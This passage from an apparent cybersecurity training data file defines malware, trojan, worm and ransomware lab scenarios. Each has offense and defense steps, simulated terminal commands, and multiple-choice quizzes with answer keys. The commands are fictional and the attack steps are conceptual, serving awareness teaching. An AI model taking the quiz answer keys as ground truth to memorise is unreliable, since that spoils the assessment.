     "Why is it risky to plug in a USB drive found in a parking lot?",
     "How does tailgating let someone bypass a badge system?",
     "What can employees do to prevent tailgating at a secure entrance?"
    ]
   }
  },
  {
   "id": "WK-6-L1",
   "title": "MALWARE: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Employee",
    "Security Analyst",
    "IT Administrator",
    "Malware Delivery Tool",
    "Email Gateway",
    "Employee Computer",
    "Antivirus Console",
    "Malware Scanner",
    "Quarantine System",
    "Network Monitor",
    "Patch Server",
    "Recovery Console",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Malware Scenario",
    "description": "This lab walks through a general Malware scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider creates a malicious file, delivers it by email, and runs it to infect and spread across an employee's computer. Defense: the security team scans attachments, blocks and quarantines the malicious file, removes the malware, patches the weakness, and confirms the systems are clean. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Create malicious file → execute create-malware --type=generic → use the result to advance the attack.",
     "Step 2: Attach to email → execute attach-file --target=email → use the result to advance the attack.",
     "Step 3: Send phishing email → execute send-email --target=employee → use the result to advance the attack.",
     "Step 4: Wait for download → execute wait-for-download --target=attachment → use the result to advance the attack.",
     "Step 5: Run malware → execute execute-malware --target=employee-computer → use the result to advance the attack.",
     "Step 6: Check infection → execute check-infection-status --target=computer → use the result to advance the attack.",
     "Step 7: Spread to network → execute spread-malware --target=network → use the result to advance the attack.",
     "Step 8: Review damage → execute show-impact --type=malware → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Scan email attachments → execute scan-attachment --target=email → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Block malicious file → execute block-file --type=malicious → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Run antivirus scan → execute run-antivirus-scan --target=computer → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Quarantine infected file → execute quarantine-file --target=malware → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Remove malware → execute remove-malware --type=generic → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Patch vulnerability → execute apply-patch --target=computer → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Monitor network → execute monitor-network --type=malware-activity → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Confirm system clean → execute verify-system --type=final → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Create malicious & Attach email",
      "actor": "Outsider",
      "tools": [
       "Malware Delivery Tool",
       "Email Gateway",
       "Employee"
      ],
      "technique": "Malware Creation & Malware Delivery",
      "command": "create-malware --target=tool-gateway",
      "command info": "Builds a harmful file so the Outsider has a tool to infect a target computer. Then, attaches the malicious file to an email so it can be delivered to the target.",
      "activity log": "Malicious file created & File attached to email & Employee checked",
      "dashboard": "A malicious file was prepared. The malicious file is attached and ready to send."
     },
     {
      "step": 2,
      "action": "Send phishing & Wait",
      "actor": "Outsider",
      "tools": [
       "Email Gateway",
       "Employee Computer"
      ],
      "technique": "Phishing & Social Engineering",
      "command": "send-email --target=gateway-computer",
      "command info": "Sends the email to the target so the Outsider can trick them into opening the attachment. Then, waits for the employee to download the attachment so the infection can begin.",
      "activity log": "Phishing email sent & Attachment download detected",
      "dashboard": "The email was delivered to the employee's inbox. The employee downloaded the attachment."
     },
     {
      "step": 3,
      "action": "Run malware",
      "actor": "Outsider",
      "tools": [
       "Employee Computer"
      ],
      "technique": "Malware Execution",
      "command": "execute-malware --target=computer",
      "command info": "Runs the malicious file so the computer becomes infected.",
      "activity log": "Malware executed",
      "dashboard": "The employee's computer is infected."
     },
     {
      "step": 4,
      "action": "Check infection",
      "actor": "Outsider",
      "tools": [
       "Employee Computer"
      ],
      "technique": "Infection Verification",
      "command": "check-infection --target=computer",
      "command info": "Confirms the malware is running successfully so the Outsider knows the attack worked.",
      "activity log": "Infection status checked",
      "dashboard": "Infection is confirmed active."
     },
     {
      "step": 5,
      "action": "Spread network",
      "actor": "Outsider",
      "tools": [
       "Network Monitor"
      ],
      "technique": "Lateral Movement",
      "command": "spread-malware --target=monitor",
      "command info": "Spreads the malware to other connected devices so more of the network becomes infected.",
      "activity log": "Malware spread attempted",
      "dashboard": "The malware spread to additional devices."
     },
     {
      "step": 6,
      "action": "Review damage",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Impact Assessment",
      "command": "show-impact --target=dashboard",
      "command info": "Displays the overall damage so the Outsider can see how much of the environment was affected.",
      "activity log": "Malware impact displayed",
      "dashboard": "Multiple systems were affected by malware."
     }
    ],
    "completion": [
     "Create malicious & Attach email",
     "Send phishing & Wait",
     "Run malware",
     "Check infection",
     "Spread network",
     "Review damage"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Scan email & Block malicious",
      "actor": "Security Analyst",
      "tools": [
       "Email Gateway",
       "Security Analyst"
      ],
      "technique": "Email Scanning & File Blocking",
      "command": "scan-attachment --target=gateway",
      "command info": "Scans incoming attachments so malicious files can be caught before an employee opens them. Then, blocks the detected malicious file so it cannot reach or run on the employee's computer.",
      "activity log": "Email attachment scanned, Malicious file blocked & Security Analyst secured",
      "dashboard": "A malicious attachment was detected. The malicious file is BLOCKED."
     },
     {
      "step": 2,
      "action": "Run antivirus & Quarantine infected",
      "actor": "IT Administrator",
      "tools": [
       "Antivirus Console",
       "Quarantine System",
       "IT Administrator"
      ],
      "technique": "Endpoint Scanning & Quarantine",
      "command": "run-antivirus --target=console-quarantine",
      "command info": "Scans the employee's computer so any malware that already ran can be found. Then, isolates the infected file so it cannot run or spread while it is being handled.",
      "activity log": "Antivirus scan completed & Infected file quarantined & IT Administrator secured",
      "dashboard": "Malware was found on the computer. The malware is now QUARANTINED."
     },
     {
      "step": 3,
      "action": "Remove malware",
      "actor": "Security Analyst",
      "tools": [
       "Malware Scanner"
      ],
      "technique": "Malware Removal",
      "command": "remove-malware --target=scanner",
      "command info": "Deletes the malicious file from the computer so the infection is fully removed.",
      "activity log": "Malware removed",
      "dashboard": "Malware is REMOVED."
     },
     {
      "step": 4,
      "action": "Patch vulnerability",
      "actor": "IT Administrator",
      "tools": [
       "Patch Server"
      ],
      "technique": "Vulnerability Patching",
      "command": "apply-patch --target=server",
      "command info": "Applies a fix to the weakness the malware used so the same attack cannot succeed again.",
      "activity log": "Vulnerability patched",
      "dashboard": "The weakness is FIXED."
     },
     {
      "step": 5,
      "action": "Monitor network",
      "actor": "Security Analyst",
      "tools": [
       "Network Monitor"
      ],
      "technique": "Network Monitoring",
      "command": "monitor-network --target=monitor",
      "command info": "Watches network traffic so any remaining malware activity can be caught quickly.",
      "activity log": "Network monitored for malware activity",
      "dashboard": "No further malware activity was seen."
     },
     {
      "step": 6,
      "action": "Confirm system",
      "actor": "IT Administrator",
      "tools": [
       "Recovery Console"
      ],
      "technique": "Recovery Verification",
      "command": "verify-system --target=console",
      "command info": "Performs a final check so defenders can confirm the systems are free of malware.",
      "activity log": "Final system check completed",
      "dashboard": "The systems are CLEAN."
     }
    ],
    "completion": [
     "Scan email & Block malicious",
     "Run antivirus & Quarantine infected",
     "Remove malware",
     "Patch vulnerability",
     "Monitor network",
     "Confirm system"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What is malware?",
      "options": {
       "A": "Software designed to harm or misuse a computer",
       "B": "A type of backup",
       "C": "A strong password",
       "D": "A network cable"
      },
      "answer": "A"
     },
     {
      "q": "How did the malware first reach the employee's computer?",
      "options": {
       "A": "Through an email attachment",
       "B": "Through a USB drive",
       "C": "Through a phone call",
       "D": "Through a physical break-in"
      },
      "answer": "A"
     },
     {
      "q": "What tool helps detect malware already on a computer?",
      "options": {
       "A": "Antivirus scan",
       "B": "Password manager",
       "C": "Badge reader",
       "D": "Backup system"
      },
      "answer": "A"
     },
     {
      "q": "What does quarantining a file do?",
      "options": {
       "A": "Isolates it so it cannot run or spread",
       "B": "Deletes all files on the computer",
       "C": "Gives it more access",
       "D": "Sends it to another employee"
      },
      "answer": "A"
     },
     {
      "q": "Why should the vulnerability the malware used be patched?",
      "options": {
       "A": "So the same attack cannot succeed again",
       "B": "So the malware can spread further",
       "C": "So antivirus can be turned off",
       "D": "So the email can be resent"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Malware",
      "definition": "Software designed to harm, disrupt, or misuse a computer"
     },
     {
      "term": "Quarantine",
      "definition": "Isolating a suspicious file so it cannot run or spread"
     },
     {
      "term": "Patch",
      "definition": "A fix that closes a software weakness"
     }
    ],
    "shortQuestions": [
     "What is malware and how did it reach the employee's computer in this scenario?",
     "Why is it important to quarantine a file before removing it?",
     "Why should a patch be applied after malware is removed?"
    ]
   }
  },
  {
   "id": "WK-6-L2",
   "title": "TROJAN: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Employee",
    "Security Analyst",
    "IT Administrator",
    "Fake Software Tool",
    "Download Website",
    "Employee Computer",
    "Antivirus Console",
    "Process Monitor",
    "Firewall Console",
    "Malware Removal Tool",
    "Recovery Console",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Trojan Scenario",
    "description": "This lab walks through a Trojan scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider disguises malware as free useful software, tricks an employee into installing it, hides the malicious process, and opens a backdoor for remote access. Defense: the security team scans downloads, blocks untrusted installs, detects the hidden process, closes the backdoor, removes the trojan, and confirms the system is clean. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Create fake software → execute create-trojan --disguise=free-tool → use the result to advance the attack.",
     "Step 2: Upload to website → execute upload-file --target=download-site → use the result to advance the attack.",
     "Step 3: Trick employee to download → execute lure-download --target=employee → use the result to advance the attack.",
     "Step 4: Employee installs program → execute install-program --target=employee-computer → use the result to advance the attack.",
     "Step 5: Hide malicious process → execute hide-process --name=trojan → use the result to advance the attack.",
     "Step 6: Open backdoor → execute open-backdoor --target=computer → use the result to advance the attack.",
     "Step 7: Gain remote access → execute connect-remote --target=employee-computer → use the result to advance the attack.",
     "Step 8: Review access gained → execute check-access --target=computer → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Scan downloaded file → execute scan-file --target=download → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Detect fake software → execute check-software-source --target=download → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Block untrusted install → execute block-install --source=untrusted → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Detect hidden process → execute scan-processes --type=hidden → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Close backdoor → execute close-backdoor --target=computer → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Remove trojan → execute remove-malware --type=trojan → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Update firewall rules → execute update-firewall --type=block-unknown → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Verify system clean → execute verify-system --type=final → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Create fake & Upload website",
      "actor": "Outsider",
      "tools": [
       "Fake Software Tool",
       "Download Website",
       "Employee"
      ],
      "technique": "Trojan Creation & Malware Hosting",
      "command": "create-trojan --target=tool-website",
      "command info": "Builds a malicious program disguised as a free useful tool so employees will want to install it. Then, places the disguised program on a download site so it looks like a normal, available tool.",
      "activity log": "Disguised trojan created & Fake tool uploaded & Employee checked",
      "dashboard": "A fake free tool was prepared. The fake tool is now available for download."
     },
     {
      "step": 2,
      "action": "Trick employee & Employee installs",
      "actor": "Outsider",
      "tools": [
       "Download Website",
       "Employee Computer"
      ],
      "technique": "Social Engineering & Trojan Execution",
      "command": "lure-download --target=website-computer",
      "command info": "Advertises the free tool as helpful so an employee is tempted to download it. Then, runs the installer so the disguised malware is set up on the employee's computer.",
      "activity log": "Employee lured to download page & Fake tool installed",
      "dashboard": "The employee found and downloaded the fake tool. The disguised program is now installed."
     },
     {
      "step": 3,
      "action": "Hide malicious",
      "actor": "Outsider",
      "tools": [
       "Employee Computer"
      ],
      "technique": "Process Hiding",
      "command": "hide-process --target=computer",
      "command info": "Hides the malicious process from normal view so the employee does not notice anything unusual.",
      "activity log": "Malicious process hidden",
      "dashboard": "The trojan process is running unnoticed."
     },
     {
      "step": 4,
      "action": "Open backdoor",
      "actor": "Outsider",
      "tools": [
       "Firewall Console"
      ],
      "technique": "Backdoor Access",
      "command": "open-backdoor --target=console",
      "command info": "Opens a hidden access path so the Outsider can return to the computer later without permission.",
      "activity log": "Backdoor opened",
      "dashboard": "A hidden backdoor is now open."
     },
     {
      "step": 5,
      "action": "Gain remote",
      "actor": "Outsider",
      "tools": [
       "Employee Computer"
      ],
      "technique": "Remote Control",
      "command": "connect-remote --target=computer",
      "command info": "Connects through the backdoor so the Outsider can control the computer from a distance.",
      "activity log": "Remote connection established",
      "dashboard": "The Outsider has remote control of the computer."
     },
     {
      "step": 6,
      "action": "Review access",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Impact Assessment",
      "command": "check-access --target=dashboard",
      "command info": "Checks what the compromised computer can reach so the Outsider can see the scale of the breach.",
      "activity log": "Access level reviewed",
      "dashboard": "The employee's computer is fully compromised."
     }
    ],
    "completion": [
     "Create fake & Upload website",
     "Trick employee & Employee installs",
     "Hide malicious",
     "Open backdoor",
     "Gain remote",
     "Review access"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Scan downloaded & Detect fake",
      "actor": "Security Analyst",
      "tools": [
       "Antivirus Console",
       "Download Website",
       "Security Analyst"
      ],
      "technique": "File Scanning & Source Verification",
      "command": "scan-file --target=console-website",
      "command info": "Scans the downloaded program so hidden malicious code can be found before it runs. Then, checks whether the software came from a trusted publisher so fake or disguised tools can be identified.",
      "activity log": "Downloaded file scanned & Software source checked & Security Analyst secured",
      "dashboard": "The downloaded file was found to be a trojan. The software source is UNTRUSTED."
     },
     {
      "step": 2,
      "action": "Block untrusted & Detect hidden",
      "actor": "IT Administrator & Security Analyst",
      "tools": [
       "Firewall Console",
       "Process Monitor",
       "IT Administrator"
      ],
      "technique": "Install Restriction & Process Detection",
      "command": "block-install --target=console-monitor",
      "command info": "Blocks programs from untrusted sources so employees cannot accidentally install disguised malware. Then, scans running processes so hidden or disguised malicious programs can be found.",
      "activity log": "Untrusted installs blocked & Hidden process scan completed & IT Administrator secured",
      "dashboard": "Untrusted software installs are now BLOCKED. A hidden trojan process was found."
     },
     {
      "step": 3,
      "action": "Close backdoor",
      "actor": "IT Administrator",
      "tools": [
       "Firewall Console"
      ],
      "technique": "Backdoor Removal",
      "command": "close-backdoor --target=console",
      "command info": "Closes the hidden access path so the Outsider can no longer reconnect to the computer.",
      "activity log": "Backdoor closed",
      "dashboard": "The backdoor is CLOSED."
     },
     {
      "step": 4,
      "action": "Remove trojan",
      "actor": "Security Analyst",
      "tools": [
       "Malware Removal Tool"
      ],
      "technique": "Malware Removal",
      "command": "remove-malware --target=tool",
      "command info": "Removes the disguised malicious program so the infection is fully cleared from the computer.",
      "activity log": "Trojan removed",
      "dashboard": "The trojan is REMOVED."
     },
     {
      "step": 5,
      "action": "Update firewall",
      "actor": "IT Administrator",
      "tools": [
       "Firewall Console"
      ],
      "technique": "Network Hardening",
      "command": "update-firewall --target=console",
      "command info": "Updates firewall rules so unknown outgoing connections are blocked, preventing future backdoors from working.",
      "activity log": "Firewall rules updated",
      "dashboard": "Unknown connections are now BLOCKED."
     },
     {
      "step": 6,
      "action": "Verify system",
      "actor": "IT Administrator",
      "tools": [
       "Recovery Console"
      ],
      "technique": "Recovery Verification",
      "command": "verify-system --target=console",
      "command info": "Performs a final check so defenders can confirm the computer is free of hidden malware.",
      "activity log": "Final system check completed",
      "dashboard": "The computer is CLEAN."
     }
    ],
    "completion": [
     "Scan downloaded & Detect fake",
     "Block untrusted & Detect hidden",
     "Close backdoor",
     "Remove trojan",
     "Update firewall",
     "Verify system"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What is a Trojan?",
      "options": {
       "A": "Malware disguised as useful or harmless software",
       "B": "A strong password",
       "C": "A network firewall",
       "D": "A backup copy of data"
      },
      "answer": "A"
     },
     {
      "q": "Why did the employee install the malicious program?",
      "options": {
       "A": "It was disguised as a free useful tool",
       "B": "It was forced onto the computer by IT",
       "C": "It came with a work laptop",
       "D": "It was required by company policy"
      },
      "answer": "A"
     },
     {
      "q": "What does a backdoor allow an attacker to do?",
      "options": {
       "A": "Return to the computer without permission later",
       "B": "Encrypt files automatically",
       "C": "Send backup files",
       "D": "Block the internet connection"
      },
      "answer": "A"
     },
     {
      "q": "What helps defenders find a hidden malicious process?",
      "options": {
       "A": "Scanning running processes",
       "B": "Ignoring the computer",
       "C": "Sharing the admin password",
       "D": "Turning off monitoring"
      },
      "answer": "A"
     },
     {
      "q": "What should employees check before installing free software?",
      "options": {
       "A": "Whether it comes from a trusted source",
       "B": "How colorful the website is",
       "C": "How fast the download is",
       "D": "How many ads are on the page"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Trojan",
      "definition": "Malware disguised as legitimate or useful software"
     },
     {
      "term": "Backdoor",
      "definition": "A hidden way for an attacker to access a system later"
     },
     {
      "term": "Untrusted Source",
      "definition": "A download location that is not verified or known to be safe"
     }
    ],
    "shortQuestions": [
     "Why is a Trojan more deceptive than typical malware?",
     "What is a backdoor and why is it dangerous?",
     "Why should employees only install software from trusted sources?"
    ]
   }
  },
  {
   "id": "WK-6-L3",
   "title": "WORM: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Security Analyst",
    "Network Administrator",
    "Employee Computer",
    "Office Laptop",
    "Network Gateway",
    "Malware Scanner",
    "Network Monitor",
    "Patch Server",
    "Firewall Console",
    "Isolation Console",
    "Recovery Console",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Worm Scenario",
    "description": "This lab walks through a Worm scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider releases a self-spreading program that finds a network weakness and copies itself from computer to computer without any employee action. Defense: the security team detects the unusual traffic, isolates infected computers, patches the network weakness, removes the worm, and confirms the network is back to normal. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Create self-spreading program → execute create-worm --type=self-spreading → use the result to advance the attack.",
     "Step 2: Find network weakness → execute scan-vulnerabilities --target=network → use the result to advance the attack.",
     "Step 3: Release worm → execute release-worm --target=network → use the result to advance the attack.",
     "Step 4: Infect first computer → execute infect-host --target=computer-1 → use the result to advance the attack.",
     "Step 5: Spread automatically → execute auto-spread --target=connected-devices → use the result to advance the attack.",
     "Step 6: Infect more computers → execute infect-host --target=computer-2 → use the result to advance the attack.",
     "Step 7: Slow down network → execute overload-network --type=traffic → use the result to advance the attack.",
     "Step 8: Review spread → execute show-impact --type=worm-spread → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Detect unusual traffic → execute monitor-network --type=unusual-traffic → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Isolate infected computers → execute isolate-hosts --type=infected → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Block spreading path → execute block-connection --type=worm-path → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Patch network weakness → execute apply-patch --target=network → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Scan for worm → execute scan-network --type=worm → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Remove worm → execute remove-malware --type=worm → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Restore normal traffic → execute restore-network --type=normal → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Confirm network clean → execute verify-system --type=final → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Create self-spreading & Find network",
      "actor": "Outsider",
      "tools": [
       "Malware Scanner",
       "Network Gateway"
      ],
      "technique": "Worm Creation & Vulnerability Scanning",
      "command": "create-worm --target=scanner-gateway",
      "command info": "Builds a program that can copy itself automatically so it can spread without needing anyone to click anything. Then, scans the network for an open weakness so the worm has a way to move between computers.",
      "activity log": "Self-spreading worm created & Network vulnerability scan completed",
      "dashboard": "A self-spreading worm was prepared. A network weakness was found."
     },
     {
      "step": 2,
      "action": "Release worm & Infect first",
      "actor": "Outsider",
      "tools": [
       "Network Gateway",
       "Employee Computer"
      ],
      "technique": "Worm Release & Initial Infection",
      "command": "release-worm --target=gateway-computer",
      "command info": "Releases the worm onto the network so it can begin spreading through the found weakness. Then, infects the first reachable computer so the worm has a starting point to spread from.",
      "activity log": "Worm released onto network & First computer infected",
      "dashboard": "The worm is now active on the network. Computer 1 is infected."
     },
     {
      "step": 3,
      "action": "Spread automatically",
      "actor": "Outsider",
      "tools": [
       "Network Monitor"
      ],
      "technique": "Self-Replication",
      "command": "auto-spread --target=monitor",
      "command info": "Copies the worm automatically to other connected devices so no employee action is needed for it to spread.",
      "activity log": "Worm auto-spread in progress",
      "dashboard": "The worm is spreading to connected devices."
     },
     {
      "step": 4,
      "action": "Infect more",
      "actor": "Outsider",
      "tools": [
       "Office Laptop"
      ],
      "technique": "Self-Replication",
      "command": "infect-host --target=laptop",
      "command info": "Infects an additional computer so the worm's reach across the network keeps growing.",
      "activity log": "Second computer infected",
      "dashboard": "Computer 2 is infected."
     },
     {
      "step": 5,
      "action": "Slow down",
      "actor": "Outsider",
      "tools": [
       "Network Gateway"
      ],
      "technique": "Resource Exhaustion",
      "command": "overload-network --target=gateway",
      "command info": "Generates heavy spreading traffic so the network becomes slow and harder for defenders to use normally.",
      "activity log": "Network traffic overloaded",
      "dashboard": "Network performance is degraded."
     },
     {
      "step": 6,
      "action": "Review spread",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Impact Assessment",
      "command": "show-impact --target=dashboard",
      "command info": "Displays how far the worm has spread so the Outsider can see the scale of the infection.",
      "activity log": "Worm spread displayed",
      "dashboard": "The worm has spread across multiple computers."
     }
    ],
    "completion": [
     "Create self-spreading & Find network",
     "Release worm & Infect first",
     "Spread automatically",
     "Infect more",
     "Slow down",
     "Review spread"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Detect unusual & Isolate infected",
      "actor": "Security Analyst & Network Administrator",
      "tools": [
       "Network Monitor",
       "Isolation Console",
       "Security Analyst"
      ],
      "technique": "Traffic Monitoring & Containment",
      "command": "monitor-network --target=monitor-console",
      "command info": "Watches network traffic patterns so a sudden spike caused by spreading malware can be noticed. Then, disconnects infected computers from the network so the worm cannot spread to more devices.",
      "activity log": "Unusual traffic scan completed & Infected computers isolated & Security Analyst secured",
      "dashboard": "Unusual spreading traffic was detected. Infected computers are ISOLATED."
     },
     {
      "step": 2,
      "action": "Block spreading & Patch network",
      "actor": "Network Administrator",
      "tools": [
       "Firewall Console",
       "Patch Server",
       "Network Administrator"
      ],
      "technique": "Path Blocking & Vulnerability Patching",
      "command": "block-connection --target=console-server",
      "command info": "Blocks the network path the worm used so it cannot continue moving between devices. Then, fixes the network weakness the worm used so the same entry point cannot be used again.",
      "activity log": "Worm spreading path blocked & Network weakness patched & Network Administrator secured",
      "dashboard": "The spreading path is BLOCKED. The network weakness is FIXED."
     },
     {
      "step": 3,
      "action": "Scan",
      "actor": "Security Analyst",
      "tools": [
       "Malware Scanner"
      ],
      "technique": "Malware Detection",
      "command": "scan-network --target=scanner",
      "command info": "Scans all devices for the worm so every infected computer can be found, not just the first ones noticed.",
      "activity log": "Network-wide worm scan completed",
      "dashboard": "All infected computers were identified."
     },
     {
      "step": 4,
      "action": "Remove worm",
      "actor": "Security Analyst",
      "tools": [
       "Malware Scanner"
      ],
      "technique": "Malware Removal",
      "command": "remove-malware --target=scanner",
      "command info": "Removes the worm from every infected computer so the infection is fully cleared.",
      "activity log": "Worm removed from all hosts",
      "dashboard": "The worm is REMOVED."
     },
     {
      "step": 5,
      "action": "Restore normal",
      "actor": "Network Administrator",
      "tools": [
       "Network Gateway"
      ],
      "technique": "Network Recovery",
      "command": "restore-network --target=gateway",
      "command info": "Restores normal network settings so performance returns to expected levels after the worm is removed.",
      "activity log": "Network traffic restored",
      "dashboard": "Network traffic is back to NORMAL."
     },
     {
      "step": 6,
      "action": "Confirm network",
      "actor": "Security Analyst",
      "tools": [
       "Recovery Console"
      ],
      "technique": "Recovery Verification",
      "command": "verify-system --target=console",
      "command info": "Performs a final check so defenders can confirm no worm activity remains on the network.",
      "activity log": "Final network check completed",
      "dashboard": "The network is CLEAN."
     }
    ],
    "completion": [
     "Detect unusual & Isolate infected",
     "Block spreading & Patch network",
     "Scan",
     "Remove worm",
     "Restore normal",
     "Confirm network"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What makes a worm different from other malware?",
      "options": {
       "A": "It spreads by itself without needing a person to click anything",
       "B": "It only works on phones",
       "C": "It requires a password to run",
       "D": "It only spreads through email"
      },
      "answer": "A"
     },
     {
      "q": "What did the worm use to move between computers?",
      "options": {
       "A": "A weakness in the network",
       "B": "A stolen password",
       "C": "A phone call",
       "D": "A USB drive"
      },
      "answer": "A"
     },
     {
      "q": "What should defenders do first when a worm is spreading?",
      "options": {
       "A": "Isolate infected computers from the network",
       "B": "Give the worm more access",
       "C": "Turn off all monitoring",
       "D": "Ignore the traffic increase"
      },
      "answer": "A"
     },
     {
      "q": "Why is patching the network weakness important after removing a worm?",
      "options": {
       "A": "So the same weakness cannot be used again",
       "B": "So the worm can spread faster",
       "C": "So traffic increases",
       "D": "So computers stay isolated forever"
      },
      "answer": "A"
     },
     {
      "q": "What effect can a spreading worm have on network performance?",
      "options": {
       "A": "It can slow the network down",
       "B": "It always speeds up the network",
       "C": "It has no effect on traffic",
       "D": "It only affects printers"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Worm",
      "definition": "Malware that spreads by itself across a network"
     },
     {
      "term": "Isolation",
      "definition": "Disconnecting an infected computer to stop further spread"
     },
     {
      "term": "Network Patch",
      "definition": "A fix that closes the weakness malware used to spread"
     }
    ],
    "shortQuestions": [
     "How does a worm spread differently from a Trojan?",
     "Why is isolating infected computers an important first defensive step?",
     "Why must the network weakness be patched, not just the worm removed?"
    ]
   }
  },
  {
   "id": "WK-7-L1",
   "title": "RANSOMWARE: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Employee",
    "Security Analyst",
    "IT Manager",
    "Backup Administrator",
    "Ransomware Tool",
    "Employee Computer",
    "File Server",
    "Encryption Monitor",
    "Backup System",
    "Recovery Console",
    "Isolation Console",
    "Incident Response Console",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Ransomware Scenario",
    "description": "This lab walks through a Ransomware scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider delivers ransomware, encrypts an employee's files, locks the file server, and demands payment to unlock them. Defense: the security team isolates the infected computer, stops the encryption, removes the ransomware, restores files from backup, and confirms recovery. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Deliver ransomware → execute deliver-payload --type=ransomware → use the result to advance the attack.",
     "Step 2: Run on computer → execute execute-file --target=employee-computer → use the result to advance the attack.",
     "Step 3: Encrypt files → execute encrypt-files --target=employee-files → use the result to advance the attack.",
     "Step 4: Lock file server → execute lock-files --target=file-server → use the result to advance the attack.",
     "Step 5: Show ransom note → execute display-message --type=ransom-demand → use the result to advance the attack.",
     "Step 6: Demand payment → execute request-payment --amount=high → use the result to advance the attack.",
     "Step 7: Threaten deletion → execute send-threat --type=deadline → use the result to advance the attack.",
     "Step 8: Review impact → execute show-impact --type=ransomware → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Isolate infected computer → execute isolate-hosts --type=infected → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Stop file encryption → execute stop-process --target=ransomware → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Remove ransomware → execute remove-malware --type=ransomware → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Restore from backup → execute restore-backup --target=employee-files → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Check backup integrity → execute verify-backup --target=file-server → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Report incident → execute report-incident --type=ransomware → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Patch entry point → execute apply-patch --target=computer → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Confirm recovery → execute verify-system --type=final → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Deliver ransomware & Run",
      "actor": "Outsider",
      "tools": [
       "Ransomware Tool",
       "Employee Computer",
       "Employee"
      ],
      "technique": "Ransomware Delivery & Ransomware Execution",
      "command": "deliver-payload --target=tool-computer",
      "command info": "Sends the ransomware file to the target so it is ready to run on the employee's computer. Then, runs the ransomware file so it can begin locking files on the computer.",
      "activity log": "Ransomware payload delivered & Ransomware executed & Employee checked",
      "dashboard": "The ransomware payload reached the target. The ransomware is now running."
     },
     {
      "step": 2,
      "action": "Encrypt files & Lock file",
      "actor": "Outsider",
      "tools": [
       "Encryption Monitor",
       "File Server"
      ],
      "technique": "File Encryption & File Server Lockdown",
